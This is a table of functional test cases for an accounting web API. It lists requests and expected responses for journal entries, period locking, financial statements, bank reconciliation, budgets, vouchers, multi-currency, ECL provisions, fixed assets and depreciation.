| TC-ACC-023 | Accounting | Create journal entry with 6 decimal amounts | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000.123456},{"accountId":"ACC-002","credit":1000.123456}],"date":"2026-06-27","description":"6 decimal entry"} | 200, amounts rounded to 2 decimal places, 1000.12 |
| TC-ACC-024 | Accounting | Create journal entry with max decimal precision (paise) | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":99999999.99},{"accountId":"ACC-002","credit":99999999.99}],"date":"2026-06-27","description":"Large entry"} | 200, entry created with NPR 9,99,99,999.99 |
| TC-ACC-025 | Accounting | Create journal entry exceeding max amount limit | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":9999999999.99},{"accountId":"ACC-002","credit":9999999999.99}],"date":"2026-06-27","description":"Overlimit entry"} | 400, validation error "Amount exceeds maximum allowed value" |
| TC-ACC-026 | Accounting | Update journal entry description | Owner/Admin token with accounting.manage | 1. PATCH /api/accounting/journal-entries/JE-001 {"description":"Updated description"} | 200, description updated to "Updated description" |
| TC-ACC-027 | Accounting | Update journal entry with rebalanced amounts | Owner/Admin token with accounting.manage | 1. PATCH /api/accounting/journal-entries/JE-001 {"entries":[{"accountId":"ACC-001","debit":2000},{"accountId":"ACC-002","credit":2000}]} | 200, amounts updated, still balanced |
| TC-ACC-028 | Accounting | Update journal entry making it unbalanced | Owner/Admin token with accounting.manage | 1. PATCH /api/accounting/journal-entries/JE-001 {"entries":[{"accountId":"ACC-001","debit":2000},{"accountId":"ACC-002","credit":1500}]} | 400, "Total debits must equal total credits" |
| TC-ACC-029 | Accounting | Update journal entry with new date in different open period | Owner/Admin token with accounting.manage | 1. PATCH /api/accounting/journal-entries/JE-001 {"date":"2026-07-01"} | 200, date updated to 2026-07-01 in July period |
| TC-ACC-030 | Accounting | Update journal entry with date in locked period | Owner/Admin token with accounting.manage | 1. PATCH /api/accounting/journal-entries/JE-001 {"date":"2025-01-15"} where target period is locked | 400, "Fiscal period is locked, no mutations allowed" |
| TC-ACC-031 | Accounting | Update non-existent journal entry | Owner/Admin token with accounting.manage | 1. PATCH /api/accounting/journal-entries/JE-999 {"description":"Update"} | 404, "Journal entry JE-999 not found" |
| TC-ACC-032 | Accounting | Delete journal entry (unposted/Draft) | Owner/Admin token with accounting.manage | 1. DELETE /api/accounting/journal-entries/JE-001 where entry status is "Draft" | 200, entry deleted |
| TC-ACC-033 | Accounting | Delete journal entry (posted) | Owner/Admin token with accounting.manage | 1. DELETE /api/accounting/journal-entries/JE-001 where entry status is "Posted" | 400, "Cannot delete a posted journal entry, reverse it instead" |
| TC-ACC-034 | Accounting | Delete journal entry in locked period | Owner/Admin token with accounting.manage | 1. DELETE /api/accounting/journal-entries/JE-005 where period is locked | 400, "Fiscal period is locked, no mutations allowed" |
| TC-ACC-035 | Accounting | Delete non-existent journal entry | Owner/Admin token with accounting.manage | 1. DELETE /api/accounting/journal-entries/JE-999 | 404, "Journal entry JE-999 not found" |
| TC-ACC-036 | Accounting | Reverse a posted journal entry | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-001/reverse {"date":"2026-06-28","description":"Reversal of JE-001"} | 200, new reversal entry created with debits/credits swapped, linked to JE-001 |
| TC-ACC-037 | Accounting | Reverse a journal entry that was already reversed | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-001/reverse where JE-001 is already a reversal entry | 400, "Cannot reverse a reversal entry" |
| TC-ACC-038 | Accounting | Reverse a draft journal entry | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-002/reverse where JE-002 is Draft | 400, "Only posted entries can be reversed" |
| TC-ACC-039 | Accounting | Correct a journal entry (create correction entry) | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-001/correct {"entries":[{"accountId":"ACC-001","debit":100},{"accountId":"ACC-003","credit":100}],"date":"2026-06-28","description":"Correction for JE-001"} | 200, correction entry created linking to JE-001 |
| TC-ACC-040 | Accounting | Atomic journal post â€” post single entry | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-001/post | 200, status changed to "Posted", ledger updated |
| TC-ACC-041 | Accounting | Atomic journal post â€” post entry in locked period | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-001/post where JE-001 date is in locked period | 400, "Fiscal period is locked" |
| TC-ACC-042 | Accounting | Atomic journal post â€” post already posted entry | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries/JE-001/post where JE-001 is already Posted | 400, "Journal entry is already posted" |
| TC-ACC-043 | Accounting | Atomic journal post â€” post with accounting.manage but user is Viewer | Viewer token | 1. POST /api/accounting/journal-entries/JE-001/post | 403, Forbidden |
| TC-ACC-044 | Accounting | Trial Balance generation â€” balanced | Owner/Admin token | 1. GET /api/accounting/trial-balance?fiscalYear=2026 | 200, sum(debits) = sum(credits), all accounts listed with balances |
| TC-ACC-045 | Accounting | Trial Balance generation â€” detection of unbalanced data | Owner/Admin token with unbalanced ledger (manual DB insertion of unequal totals) | 1. GET /api/accounting/trial-balance?fiscalYear=2026 | 200, response includes "unbalanced": true, "difference": amount |
| TC-ACC-046 | Accounting | Trial Balance â€” empty period (no entries) | Owner/Admin token | 1. GET /api/accounting/trial-balance?fiscalYear=2027 (no entries) | 200, all accounts show zero balances, sum(debits)=0, sum(credits)=0 |
| TC-ACC-047 | Accounting | Trial Balance â€” single account with debit balance | Owner/Admin token with one posted entry debiting ACC-001 5000, crediting ACC-002 5000 | 1. GET /api/accounting/trial-balance?fiscalYear=2026 | 200, ACC-001 shows debit 5000, ACC-002 shows credit 5000 |
| TC-ACC-048 | Accounting | Trial Balance â€” filter by date range | Owner/Admin token | 1. GET /api/accounting/trial-balance?startDate=2026-01-01&endDate=2026-06-30 | 200, only entries within date range included |
| TC-ACC-049 | Accounting | Trial Balance â€” paginated response | Owner/Admin token | 1. GET /api/accounting/trial-balance?fiscalYear=2026&page=1&limit=20 | 200, accounts array with pagination metadata (total, page, limit) |
| TC-ACC-050 | Accounting | Trial Balance â€” export to CSV | Owner/Admin token | 1. GET /api/accounting/trial-balance?fiscalYear=2026&export=csv | 200, Content-Type text/csv, file downloaded |
| TC-ACC-051 | Accounting | Profit & Loss statement generation | Owner/Admin token with revenue and expense entries | 1. GET /api/accounting/financials/profit-loss?fiscalYear=2026 | 200, P&L with revenue total, expense total, net profit/loss |
| TC-ACC-052 | Accounting | Profit & Loss â€” revenue only, no expenses | Owner/Admin token with revenue entries only | 1. GET /api/accounting/financials/profit-loss?fiscalYear=2026 | 200, revenue total > 0, expense total = 0, net profit = revenue |
| TC-ACC-053 | Accounting | Profit & Loss â€” expenses exceed revenue (net loss) | Owner/Admin token with expenses > revenue | 1. GET /api/accounting/financials/profit-loss?fiscalYear=2026 | 200, net profit is negative, displayed as "Net Loss (NPR X)" |
| TC-ACC-054 | Accounting | Profit & Loss â€” filter by date range | Owner/Admin token | 1. GET /api/accounting/financials/profit-loss?startDate=2026-04-01&endDate=2026-06-30 | 200, Q2 P&L statement returned |
| TC-ACC-055 | Accounting | Profit & Loss â€” include cost of goods sold | Owner/Admin token with COGS account entries | 1. GET /api/accounting/financials/profit-loss?fiscalYear=2026 | 200, gross profit = revenue - COGS, operating profit = gross profit - expenses |
| TC-ACC-056 | Accounting | Balance Sheet generation | Owner/Admin token with asset, liability, equity entries | 1. GET /api/accounting/financials/balance-sheet?fiscalYear=2026 | 200, assets = liabilities + equity, sections for current/non-current |
| TC-ACC-057 | Accounting | Balance Sheet â€” assets = liabilities + equity | Owner/Admin token with posted entries across accounts | 1. GET /api/accounting/financials/balance-sheet?fiscalYear=2026 | 200, total assets column equals total liabilities + equity |
| TC-ACC-058 | Accounting | Balance Sheet â€” imbalance detection | Owner/Admin token with corrupted ledger | 1. GET /api/accounting/financials/balance-sheet?fiscalYear=2026 | 200, "balanced": false, "difference": amount |
| TC-ACC-059 | Accounting | Balance Sheet â€” zero balances for new fiscal year | Owner/Admin token after year closing | 1. GET /api/accounting/financials/balance-sheet?fiscalYear=2026 | 200, opening balances reflect carried-forward values |
| TC-ACC-060 | Accounting | Cash Flow Statement â€” operating activities | Owner/Admin token with operating entries | 1. GET /api/accounting/financials/cash-flow?fiscalYear=2026 | 200, operating activities section with net cash from operations |
| TC-ACC-061 | Accounting | Cash Flow Statement â€” investing activities | Owner/Admin token with fixed asset purchases | 1. GET /api/accounting/financials/cash-flow?fiscalYear=2026 | 200, investing activities section with asset purchases outflow |
| TC-ACC-062 | Accounting | Cash Flow Statement â€” financing activities | Owner/Admin token with loan entries | 1. GET /api/accounting/financials/cash-flow?fiscalYear=2026 | 200, financing activities with loan proceeds/inflows |
| TC-ACC-063 | Accounting | Cash Flow Statement â€” full statement | Owner/Admin token | 1. GET /api/accounting/financials/cash-flow?fiscalYear=2026 | 200, net increase/decrease in cash, opening/closing cash balance |
| TC-ACC-064 | Accounting | Cash Flow Statement â€” indirect method | Owner/Admin token | 1. GET /api/accounting/financials/cash-flow?fiscalYear=2026&method=indirect | 200, starts with net profit, adjusts for non-cash items |
| TC-ACC-065 | Accounting | Cash Flow Statement â€” direct method | Owner/Admin token | 1. GET /api/accounting/financials/cash-flow?fiscalYear=2026&method=direct | 200, shows actual cash receipts and payments |
| TC-ACC-066 | Accounting | Ledger for specific account | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-001?fiscalYear=2026 | 200, all journal entries for ACC-001 sorted by date |
| TC-ACC-067 | Accounting | Ledger â€” account not found | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-999?fiscalYear=2026 | 404, "Account ACC-999 not found" |
| TC-ACC-068 | Accounting | Ledger â€” inactive account | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-099?fiscalYear=2026 (inactive account) | 200, warning "Account is inactive" in response |
| TC-ACC-069 | Accounting | Ledger â€” filter by date range | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-001?startDate=2026-01-01&endDate=2026-03-31 | 200, Q1 transactions for account |
| TC-ACC-070 | Accounting | Ledger â€” paginated | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-001?page=1&limit=25 | 200, paginated with first 25 entries |
| TC-ACC-071 | Accounting | Ledger â€” opening balance displayed | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-001?fiscalYear=2026 | 200, first row shows opening balance carried forward |
| TC-ACC-072 | Accounting | Ledger â€” running balance | Owner/Admin token | 1. GET /api/accounting/ledger/ACC-001?fiscalYear=2026 | 200, each row has cumulative running balance column |
| TC-ACC-073 | Accounting | General Ledger â€” all accounts | Owner/Admin token | 1. GET /api/accounting/general-ledger?fiscalYear=2026 | 200, all posted entries across all accounts, sorted by account and date |
| TC-ACC-074 | Accounting | General Ledger â€” with account grouping | Owner/Admin token | 1. GET /api/accounting/general-ledger?fiscalYear=2026&groupBy=accountType | 200, entries grouped by asset/liability/equity/revenue/expense |
| TC-ACC-075 | Accounting | General Ledger â€” date range filter | Owner/Admin token | 1. GET /api/accounting/general-ledger?startDate=2026-01-01&endDate=2026-06-30 | 200, H1 general ledger |
| TC-ACC-076 | Accounting | General Ledger â€” paginated | Owner/Admin token | 1. GET /api/accounting/general-ledger?fiscalYear=2026&page=1&limit=50 | 200, first 50 rows, shows total records count |
| TC-ACC-077 | Accounting | Bank Reconciliation â€” match statement line with ledger | Owner/Admin token with bank account and statement CSV | 1. POST /api/accounting/bank-reconciliation/upload-statement {"accountId":"ACC-BNK-001"} with CSV file | 200, statement uploaded, matched entries identified |
| TC-ACC-078 | Accounting | Bank Reconciliation â€” reconcile matched items | Owner/Admin token | 1. POST /api/accounting/bank-reconciliation/{id}/match {"statementLineId":"SL-001","journalEntryId":"JE-001"} | 200, line marked as matched |
| TC-ACC-079 | Accounting | Bank Reconciliation â€” difference detected | Owner/Admin token with mismatched statement amounts | 1. GET /api/accounting/bank-reconciliation/{id}/differences | 200, list of unmatched items with difference amounts |
| TC-ACC-080 | Accounting | Bank Reconciliation â€” unreconciled items list | Owner/Admin token | 1. GET /api/accounting/bank-reconciliation/{id}/unreconciled | 200, pending items that do not match any ledger entry |
| TC-ACC-081 | Accounting | Bank Reconciliation â€” auto-reconciliation | Owner/Admin token | 1. POST /api/accounting/bank-reconciliation/{id}/auto-reconcile | 200, count of auto-matched items returned |
| TC-ACC-082 | Accounting | Bank Reconciliation â€” manual entry adjustment | Owner/Admin token | 1. POST /api/accounting/bank-reconciliation/{id}/adjust {"amount":500,"accountId":"ACC-ADJ-001"} | 200, adjustment journal entry created, reconciliation updated |
| TC-ACC-083 | Accounting | Bank Reconciliation â€” statement vs book comparison | Owner/Admin token | 1. GET /api/accounting/bank-reconciliation/{id}/comparison | 200, side-by-side statement vs book balance with reconciling items |
| TC-ACC-084 | Accounting | Bank Reconciliation â€” complete | Owner/Admin token | 1. POST /api/accounting/bank-reconciliation/{id}/complete | 200, status changed to "Completed", closing balance recorded |
| TC-ACC-085 | Accounting | Fiscal period â€” open new period | Admin token | 1. POST /api/accounting/periods {"period":"2026-07","status":"open"} | 200, July 2026 period opened |
| TC-ACC-086 | Accounting | Fiscal period â€” close period | Admin token | 1. POST /api/accounting/close-period {"period":"2026-06","workspaceId":"ws-001"} | 200, June 2026 closed, no new entries allowed |
| TC-ACC-087 | Accounting | Fiscal period â€” lock period (prevent mutations) | Admin token | 1. POST /api/accounting/periods/lock {"period":"2026-05","workspaceId":"ws-001"} | 200, period locked, warning returned |
| TC-ACC-088 | Accounting | Fiscal period â€” unlock period | Admin token | 1. POST /api/accounting/periods/unlock {"period":"2026-05","workspaceId":"ws-001"} | 200, period unlocked, entries allowed |
| TC-ACC-089 | Accounting | Fiscal period â€” close already closed period | Admin token | 1. POST /api/accounting/close-period {"period":"2026-06"} where already closed | 400, "Period already closed" |
| TC-ACC-090 | Accounting | Fiscal period â€” lock already locked period | Admin token | 1. POST /api/accounting/periods/lock {"period":"2026-05"} where already locked | 400, "Period already locked" |
| TC-ACC-091 | Accounting | Fiscal period â€” close without admin token | Viewer token | 1. POST /api/accounting/close-period {"period":"2026-06"} | 403, Forbidden |
| TC-ACC-092 | Accounting | Fiscal period â€” list all periods | Admin token | 1. GET /api/accounting/periods?fiscalYear=2026 | 200, all 12 months listed with status (open/closed/locked) |
| TC-ACC-093 | Accounting | Fiscal year closing â€” full year close | Admin token | 1. POST /api/accounting/close-fiscal-year {"fiscalYear":"2026"} | 200, all periods closed, net income transferred to retained earnings |
| TC-ACC-094 | Accounting | Fiscal year closing â€” verify retained earnings transfer | Admin token after year close | 1. GET /api/accounting/ledger/ACC-RE?fiscalYear=2026 | 200, retained earnings account shows net profit/loss transfer entry |
| TC-ACC-095 | Accounting | Fiscal year closing â€” incomplete year (some periods still open) | Admin token | 1. POST /api/accounting/close-fiscal-year {"fiscalYear":"2026"} with Nov open | 400, "Cannot close year: period 2026-11 is still open" |
| TC-ACC-096 | Accounting | Opening balance â€” carry forward to new year | Admin token after year closing | 1. GET /api/accounting/trial-balance?fiscalYear=2027 | 200, opening balances match previous year closing balances |
| TC-ACC-097 | Accounting | Opening balance â€” manual adjustment | Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":50000},{"accountId":"ACC-OPE","credit":50000}],"date":"2027-01-01","description":"Opening balance adjustment","type":"opening"} | 200, opening balance entry created |
| TC-ACC-098 | Accounting | Opening balance â€” zero for revenue/expense accounts | Admin token after year closing | 1. GET /api/accounting/trial-balance?fiscalYear=2027 | 200, revenue and expense accounts start at zero, only balance sheet accounts carry forward |
| TC-ACC-099 | Accounting | Budget creation | Owner/Admin token | 1. POST /api/accounting/budgets {"accountId":"ACC-REV-001","fiscalYear":"2026","amount":5000000,"period":"annual"} | 200, budget created with ID BGT-001 |
| TC-ACC-100 | Accounting | Budget â€” monthly allocation | Owner/Admin token | 1. POST /api/accounting/budgets {"accountId":"ACC-REV-001","fiscalYear":"2026","amount":5000000,"period":"monthly","monthlyAllocation":[{"month":1,"amount":400000},{"month":2,"amount":400000},{"month":3,"amount":450000},{"month":4,"amount":450000},{"month":5,"amount":400000},{"month":6,"amount":400000},{"month":7,"amount":450000},{"month":8,"amount":450000},{"month":9,"amount":400000},{"month":10,"amount":400000},{"month":11,"amount":400000},{"month":12,"amount":400000}]} | 200, budget with monthly breakdowns created |
| TC-ACC-101 | Accounting | Budget â€” duplicate budget for same account/year | Owner/Admin token | 1. POST /api/accounting/budgets {"accountId":"ACC-REV-001","fiscalYear":"2026","amount":3000000} where budget already exists | 400, "Budget already exists for account ACC-REV-001 in fiscal year 2026" |
| TC-ACC-102 | Accounting | Budget vs Actuals report | Owner/Admin token | 1. GET /api/accounting/budgets/vs-actuals?fiscalYear=2026 | 200, each account shows budget, actual, variance, and variance% |
| TC-ACC-103 | Accounting | Budget vs Actuals â€” overspent account highlighted | Owner/Admin token with actual > budget | 1. GET /api/accounting/budgets/vs-actuals?fiscalYear=2026 | 200, overspent accounts flagged with "over_budget": true |
| TC-ACC-104 | Accounting | Budget vs Actuals â€” monthly comparison | Owner/Admin token | 1. GET /api/accounting/budgets/vs-actuals?fiscalYear=2026&month=6 | 200, June budget vs actual comparison |
| TC-ACC-105 | Accounting | Budget â€” update budget amount | Owner/Admin token | 1. PATCH /api/accounting/budgets/BGT-001 {"amount":6000000} | 200, budget amount updated to 60,00,000 |
| TC-ACC-106 | Accounting | Budget â€” delete budget | Owner/Admin token | 1. DELETE /api/accounting/budgets/BGT-001 | 200, budget deleted |
| TC-ACC-107 | Accounting | Cost center creation | Owner/Admin token | 1. POST /api/accounting/cost-centers {"name":"Marketing","code":"CC-MKT-001","description":"Marketing department cost center"} | 200, cost center created with ID CC-001 |
| TC-ACC-108 | Accounting | Cost center â€” duplicate code | Owner/Admin token | 1. POST /api/accounting/cost-centers {"name":"Marketing","code":"CC-MKT-001"} where code exists | 400, "Cost center code CC-MKT-001 already exists" |
| TC-ACC-109 | Accounting | Cost center allocation to journal entry | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000,"costCenterId":"CC-001"},{"accountId":"ACC-002","credit":1000,"costCenterId":"CC-001"}],"date":"2026-06-27","description":"Cost center allocation"} | 200, entry allocated to CC-001 |
| TC-ACC-110 | Accounting | Cost center â€” allocation percentage > 100% | Owner/Admin token | 1. POST /api/accounting/cost-centers/allocate {"costCenterId":"CC-001","entries":[{"journalEntryId":"JE-001","percentage":110}]} | 400, "Allocation percentage cannot exceed 100%" |
| TC-ACC-111 | Accounting | Cost center â€” report by cost center | Owner/Admin token | 1. GET /api/accounting/cost-centers/CC-001/report?fiscalYear=2026 | 200, all entries allocated to CC-001 with totals |
| TC-ACC-112 | Accounting | Cost center â€” multi-cost center allocation | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000,"costCenterId":"CC-001"},{"accountId":"ACC-001","debit":500,"costCenterId":"CC-002"},{"accountId":"ACC-002","credit":1500}],"date":"2026-06-27"} | 200, entry split across CC-001 and CC-002 |
| TC-ACC-113 | Accounting | Cost center â€” list all | Owner/Admin token | 1. GET /api/accounting/cost-centers?workspaceId=ws-001 | 200, all cost centers for workspace |
| TC-ACC-114 | Accounting | Voucher â€” payment voucher creation | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"payment","date":"2026-06-27","payee":"Vendor A","amount":50000,"accountId":"ACC-BNK-001","paymentMode":"bank"} | 200, payment voucher PV-001 created |
| TC-ACC-115 | Accounting | Voucher â€” receipt voucher creation | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"receipt","date":"2026-06-27","payer":"Customer B","amount":75000,"accountId":"ACC-BNK-001","paymentMode":"cash"} | 200, receipt voucher RV-001 created |
| TC-ACC-116 | Accounting | Voucher â€” contra voucher creation | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"contra","date":"2026-06-27","fromAccount":"ACC-BNK-001","toAccount":"ACC-BNK-002","amount":100000} | 200, contra voucher CV-001 created |
| TC-ACC-117 | Accounting | Voucher â€” journal voucher creation | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"journal","date":"2026-06-27","entries":[{"accountId":"ACC-001","debit":5000},{"accountId":"ACC-002","credit":5000}],"description":"Journal voucher"} | 200, journal voucher JV-001 created |
| TC-ACC-118 | Accounting | Voucher â€” invalid type | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"invalid","date":"2026-06-27","amount":1000} | 400, "Invalid voucher type. Must be payment, receipt, contra, or journal" |
| TC-ACC-119 | Accounting | Voucher â€” payment with insufficient balance | Owner/Admin token | 1. POST /api/accounting/vouchers {"type":"payment","amount":999999999,"accountId":"ACC-BNK-001","payee":"Test"} where account has low balance | 400, "Insufficient balance in account ACC-BNK-001" |
| TC-ACC-120 | Accounting | Voucher â€” approve voucher | Owner/Admin token | 1. POST /api/accounting/vouchers/PV-001/approve | 200, status changed to "Approved" |
| TC-ACC-121 | Accounting | Voucher â€” reject voucher | Owner/Admin token | 1. POST /api/accounting/vouchers/PV-001/reject {"reason":"Insufficient funds"} | 200, status changed to "Rejected" |
| TC-ACC-122 | Accounting | Voucher â€” print voucher | Owner/Admin token | 1. GET /api/accounting/vouchers/PV-001/print | 200, printable voucher format returned |
| TC-ACC-123 | Accounting | Voucher â€” list by type | Owner/Admin token | 1. GET /api/accounting/vouchers?type=payment&fiscalYear=2026 | 200, paginated list of payment vouchers |
| TC-ACC-124 | Accounting | Multi-currency journal entry | Owner/Admin token with foreign currency configured | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":100,"currency":"USD","exchangeRate":133.50},{"accountId":"ACC-002","credit":13350,"currency":"NPR"}],"date":"2026-06-27","description":"USD Purchase"} | 200, entry created, NPR equivalent = 100 * 133.50 = 13,350 |
| TC-ACC-125 | Accounting | Multi-currency â€” missing exchange rate | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":100,"currency":"USD"},{"accountId":"ACC-002","credit":100,"currency":"USD"}],"date":"2026-06-27","description":"Missing rate"} | 400, "Exchange rate is required for foreign currency entries" |
| TC-ACC-126 | Accounting | Multi-currency â€” mismatched NPR equivalent | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":100,"currency":"USD","exchangeRate":130},{"accountId":"ACC-002","credit":12000,"currency":"NPR"}],"date":"2026-06-27"} | 400, "NPR equivalent mismatch: expected 13000, got 12000" |
| TC-ACC-127 | Accounting | Multi-currency â€” different exchange rates for same currency | Owner/Admin token | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":100,"currency":"USD","exchangeRate":130},{"accountId":"ACC-002","credit":50,"currency":"USD","exchangeRate":131},{"accountId":"ACC-003","credit":6515,"currency":"NPR"}],"date":"2026-06-27"} | 400, "Same currency must have consistent exchange rate" |
| TC-ACC-128 | Accounting | FX revaluation calculation | Owner/Admin token | 1. POST /api/accounting/fx-revaluation {"date":"2026-06-30","rateAdjustments":[{"currency":"USD","newRate":134.50}]} | 200, revaluation entries created for forex gain/loss |
| TC-ACC-129 | Accounting | FX revaluation â€” no forex exposure | Owner/Admin token with no foreign currency balances | 1. POST /api/accounting/fx-revaluation {"date":"2026-06-30","rateAdjustments":[{"currency":"USD","newRate":134.50}]} | 200, "No foreign currency exposure found" |
| TC-ACC-130 | Accounting | FX revaluation â€” gain recognition | Owner/Admin token with USD balance at old rate 130, new rate 134.50 | 1. POST /api/accounting/fx-revaluation {"date":"2026-06-30","rateAdjustments":[{"currency":"USD","newRate":134.50}]} | 200, unrealized gain journal entry created for difference |
| TC-ACC-131 | Accounting | FX revaluation â€” loss recognition | Owner/Admin token with USD balance at old rate 135, new rate 131 | 1. POST /api/accounting/fx-revaluation {"date":"2026-06-30","rateAdjustments":[{"currency":"USD","newRate":131}]} | 200, unrealized loss journal entry created |
| TC-ACC-132 | Accounting | ECL provision calculation | Owner/Admin token with receivable accounts | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"simplified","agingBuckets":[{"days":30,"rate":0.01},{"days":60,"rate":0.05},{"days":90,"rate":0.15},{"days":365,"rate":0.50}]} | 200, ECL provision calculated, provision entry created |
| TC-ACC-133 | Accounting | ECL provision â€” no receivables | Owner/Admin token with zero receivables | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"simplified","agingBuckets":[{"days":30,"rate":0.01}]} | 200, "No receivables found, provision = 0" |
| TC-ACC-134 | Accounting | ECL provision â€” stage 1 (12-month ECL) | Owner/Admin token | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"general","stage":"stage1"} | 200, 12-month ECL calculated on performing assets |
| TC-ACC-135 | Accounting | ECL provision â€” stage 2 (lifetime ECL, not credit-impaired) | Owner/Admin token | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"general","stage":"stage2"} | 200, lifetime ECL on underperforming assets |
| TC-ACC-136 | Accounting | ECL provision â€” stage 3 (lifetime ECL, credit-impaired) | Owner/Admin token | 1. POST /api/accounting/ecl/provisions {"date":"2026-06-30","method":"general","stage":"stage3"} | 200, lifetime ECL on impaired assets |
| TC-ACC-137 | Accounting | ECL write-off | Owner/Admin token | 1. POST /api/accounting/ecl/write-offs {"receivableAccountId":"ACC-REC-001","amount":50000,"reason":"Bankruptcy of customer","date":"2026-06-30"} | 200, receivable written off, provision utilized |
| TC-ACC-138 | Accounting | ECL write-off â€” exceed provision | Owner/Admin token with provision 30000, write-off 50000 | 1. POST /api/accounting/ecl/write-offs {"receivableAccountId":"ACC-REC-001","amount":50000,"reason":"Write-off","date":"2026-06-30"} | 400, "Write-off amount exceeds available provision of 30000" |
| TC-ACC-139 | Accounting | ECL write-off â€” no provision | Owner/Admin token with zero provision | 1. POST /api/accounting/ecl/write-offs {"receivableAccountId":"ACC-REC-001","amount":10000,"reason":"Write-off","date":"2026-06-30"} | 400, "No provision available for write-off" |
| TC-ACC-140 | Accounting | ECL â€” provision reversal | Owner/Admin token | 1. POST /api/accounting/ecl/provisions/reverse {"provisionId":"ECL-001","date":"2026-07-15"} | 200, provision reversed, entry created |
| TC-ACC-141 | Accounting | Fixed asset addition | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Office Building","category":"building","cost":50000000,"purchaseDate":"2026-01-15","usefulLifeYears":50,"salvageValue":5000000,"depreciationMethod":"straight-line"} | 200, fixed asset FA-001 created |
| TC-ACC-142 | Accounting | Fixed asset â€” duplicate asset tag | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Laptop","assetTag":"AST-001","cost":120000} where tag exists | 400, "Asset tag AST-001 already exists" |
| TC-ACC-143 | Accounting | Fixed asset â€” negative salvage value | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Vehicle","cost":3000000,"salvageValue":-500000} | 400, "Salvage value cannot be negative" |
| TC-ACC-144 | Accounting | Fixed asset â€” useful life zero | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Asset","cost":100000,"usefulLifeYears":0} | 400, "Useful life must be greater than zero" |
| TC-ACC-145 | Accounting | Fixed asset â€” category validation | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Asset","cost":100000,"category":"invalid","usefulLifeYears":5} | 400, "Invalid asset category. Must be building, furniture, vehicle, equipment, or other" |
| TC-ACC-146 | Accounting | Fixed asset â€” WDV method | Owner/Admin token | 1. POST /api/accounting/fixed-assets {"name":"Computer","cost":150000,"purchaseDate":"2026-03-01","usefulLifeYears":5,"depreciationMethod":"wdv","wdvRate":40} | 200, WDV asset created with rate 40% |
| TC-ACC-147 | Accounting | Fixed asset â€” disposal | Owner/Admin token | 1. POST /api/accounting/fixed-assets/FA-001/dispose {"disposalDate":"2026-06-30","disposalAmount":48000000,"disposalType":"sale"} | 200, asset disposed, gain/loss calculated |
| TC-ACC-148 | Accounting | Fixed asset â€” disposal with profit | Owner/Admin token with asset cost 50000000, accumulated depreciation 2000000, sold for 50000000 | 1. POST /api/accounting/fixed-assets/FA-001/dispose {"disposalDate":"2026-06-30","disposalAmount":50000000,"disposalType":"sale"} | 200, gain on disposal = 50000000 - (50000000 - 2000000) = 2000000 |
| TC-ACC-149 | Accounting | Fixed asset â€” disposal with loss | Owner/Admin token with asset cost 50000000, accumulated depreciation 2000000, sold for 45000000 | 1. POST /api/accounting/fixed-assets/FA-001/dispose {"disposalDate":"2026-06-30","disposalAmount":45000000,"disposalType":"sale"} | 200, loss on disposal = (50000000 - 2000000) - 45000000 = 3000000 |
| TC-ACC-150 | Accounting | Depreciation run â€” straight-line | Owner/Admin token | 1. POST /api/accounting/depreciation/run {"date":"2026-06-30","method":"straight-line"} | 200, SL depreciation entries created for all eligible assets |
| TC-ACC-151 | Accounting | Depreciation run â€” WDV | Owner/Admin token | 1. POST /api/accounting/depreciation/run {"date":"2026-06-30","method":"wdv"} | 200, WDV depreciation entries created at configured rates |
| TC-ACC-152 | Accounting | Depreciation run â€” no assets | Owner/Admin token with no fixed assets | 1. POST /api/accounting/depreciation/run {"date":"2026-06-30"} | 200, "No fixed assets found for depreciation" |
| TC-ACC-153 | Accounting | Depreciation run â€” asset already fully depreciated | Owner/Admin token with fully depreciated asset | 1. POST /api/accounting/depreciation/run {"date":"2026-06-30"} | 200, fully depreciated assets skipped with note |
| TC-ACC-154 | Accounting | Depreciation run â€” partial period (half-year convention) | Owner/Admin token with asset purchased mid-year | 1. POST /api/accounting/depreciation/run {"date":"2026-06-30","convention":"half-year"} | 200, half-year depreciation applied |
